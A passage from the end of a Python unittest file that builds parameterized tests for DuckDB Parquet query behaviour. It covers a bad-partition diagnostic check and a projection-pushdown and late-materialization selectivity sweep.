                self.assertIn("DKP008", ids)
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_bad_partition_{bk}", _make_part_test())
        idx += 1

    # 9) Projection pushdown & late-materialization selectivity sweep (14 tests -> 247..260)
    for step in range(14):
        sel = round(0.01 + step * 0.05, 2)
        def _make_proj_test(s=sel):
            def _t(self):
                cols = [
                    ParquetColumnSpec("dt", 4.0, "RLE"),
                    ParquetColumnSpec("amt", 8.0, "DELTA_BINARY_PACKED"),
                    ParquetColumnSpec("blob", 240.0, "PLAIN"),
                ]
                res = estimate_projection_and_late_materialization(cols, ["dt", "amt"], row_count=5_000_000, filter_selectivity=s)
                self.assertLess(res["late_materialized_mb"], res["full_width_mb"])
                self.assertGreater(res["total_io_savings_pct"], 85.0)
            return _t
        setattr(TestDuckDBParquetParameterizedMatrix, f"test_{idx:03d}_late_mat_sel_{step:02d}", _make_proj_test())
        idx += 1


_attach_matrix_tests()

if __name__ == "__main__":
    unittest.main()
